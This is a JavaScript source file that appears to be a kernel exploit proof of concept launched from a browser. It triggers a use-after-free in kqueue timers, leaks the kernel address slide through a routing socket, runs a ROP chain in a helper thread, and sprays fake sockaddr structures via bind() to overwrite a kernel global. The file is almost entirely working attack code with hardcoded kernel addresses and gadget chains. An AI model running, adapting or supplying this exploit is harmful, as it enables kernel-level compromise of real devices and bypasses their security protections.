// probe383 — EVFILT -15 UAF -> write maxfilesperproc=128 via the bind storm.
//
// probe382 died of browser OOM after the helper spawned: writing 1 to the
// global the poll() nfds check uses (maxfilesperproc, 0xffffffff83b60428)
// makes every new file allocation fail. That is consistent with the write
// LANDING, but too destructive to observe.
//
// Safe oracle: write 128 (0x80) instead. Then:
//   poll(nfds=129) must return EINVAL (129 > 128)
//   poll(nfds=128) must still return 0   (128 <= 128)
// Baseline poll(129) must be 0 before the write (default maxfilesperproc is
// larger). All fds in the array are -1, so poll ignores them and only the
// nfds bound matters.
//
// Helper: arm K spread timers on kqC -> close(kqC) -> loop bind(104) with
//   +0x50 ta_pending = 128, +0x58 ta_func = 0x80472868+slide,
//   +0x60 ta_context = maxfilesperproc+slide
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, bind: 104, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 1100, BASE_NS = 100000, CAL_NS = 200000, SA_LEN = 104;
const P383_SCG = 0xffffffff83b5c310n, P383_RET180 = 0xffffffff80d08650n;
const P383_THUNK0 = 0xffffffff80472868n, P383_MAXF0 = 0xffffffff83b60428n;
const P383_BIG = 129, P383_VAL = 128;
let ch = 0, tsArr = 0, sa = 0, opt = 0, rtmts = 0, sleep100 = 0, pfds = 0, pbig = 0, clk0 = 0, clk1 = 0;
let hst = 0, hparam = 0, htl = 0, hct = 0, hpt = 0, hslot = 0, hslot2 = 0;
let kqA = -1, kqC = -1, rtmFd = -1, bsock = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P383_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, post129 = -2, post129e = -1, post128 = -2, post128e = -1;
let late129 = -2, late129e = -1, helperRet = -2, harm = -2, hclose = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildFakeSa() {
  const thunk = P383_THUNK0 + P383_SLIDE;
  const target = P383_MAXF0 + P383_SLIDE;
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write16(sa + 0x50, P383_VAL);
  write64(sa + 0x58, thunk);
  write64(sa + 0x60, target);
}
function buildBig() {
  for (let i = 0; i < P383_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff); // fd = -1
    write32(pbig + i * 8 + 4, 0);      // events/revents = 0
  }
}
function buildHelper(t) {
  const hH = hst + 0x400;
  const hb = [];
  const B = (x) => hb.push(x);
  B(t.pop_rax); B(t.ret);
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqC);
  B(t.pop_rsi); B(ch);
  B(t.pop_rdx); B(K);
  B(t.pop_rcx); B(0);
  B(t.pop_r8); B(0);
  B(t.pop_r9); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot); B(t.store_rax);
  B(t.pop_rax); B(SYS.close);
  B(t.pop_rdi); B(kqC);
  B(t.syscall_wrapper);
  B(t.pop_rdi); B(hslot2); B(t.store_rax);
  const loop = hb.length;
  for (let k = 0; k < 80; k++) {
    B(t.pop_rax); B(SYS.bind);
    B(t.pop_rdi); B(bsock);
    B(t.pop_rsi); B(sa);
    B(t.pop_rdx); B(SA_LEN);
    B(t.syscall_wrapper);
  }
  B(t.pop_rsp); B(hH + loop * 8);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(hparam + 0x00, t.pop_rax);
  write64(hparam + 0x10, hst);
  write64(hparam + 0x18, 0x400);
  write64(hparam + 0x20, htl);
  write64(hparam + 0x30, hct);
  write64(hparam + 0x38, hpt);
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  sa = malloc(SA_LEN);
  opt = malloc(16); rtmts = malloc(16); sleep100 = malloc(16);
  pfds = malloc(16); pbig = malloc(P383_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  hst = malloc(0x2000); hparam = malloc(0x68);
  htl = malloc(0x40); hct = malloc(8); hpt = malloc(8); hslot = malloc(8); hslot2 = malloc(8);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P383_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    fillBurst(); buildFakeSa();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    buildHelper(t);
    return [
      { address: thrNew, args: [hparam, 0x68], tag: 'helper' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'sleep' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P383_BIG, 0], tag: 'post129' },
      { address: t.errno_fn, args: [], tag: 'errno' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P383_BIG - 1, 0], tag: 'post128' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P383_BIG, 0], tag: 'late129' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { kqA = num(v[1]); kqC = num(v[2]); rtmFd = num(v[3]); bsock = num(v[4]); return false; }
  if (R === 1) {
    rtmRecv = num(v[4]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P383_SCG, s2 = b - P383_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P383_SLIDE = s1; leakOk = 1; } else leakOk = 0;
      beacon('P383L', `recv=${rtmRecv}|slide=0x${P383_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P383L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P383CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}`);
    return false;
  }
  if (R === 3) {
    helperRet = num(v[1]);
    try { harm = read_uint32(read_memory(hslot, 4, 's'), 0); hclose = read_uint32(read_memory(hslot2, 4, 's'), 0); } catch (x) {}
    beacon('P383H', `helper=${helperRet}|harm=${harm}|hclose=${hclose}|a=${aNs.toFixed(1)}|slide=0x${P383_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const e1p = v[2]; if (e1p !== null && e1p !== undefined) post129e = errnoAt(e1p);
    post128 = num(v[3]);
    const e2p = v[4]; if (e2p !== null && e2p !== undefined) post128e = errnoAt(e2p);
    beacon('P383P', `post129=${post129}/${post129e}|post128=${post128}/${post128e}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P383LATE', `late129=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P383', `slide=0x${P383_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|helper=${helperRet}/${harm}/${hclose}|post129=${post129}/${post129e}|post128=${post128}/${post128e}|late=${late129}/${late129e}`);
}
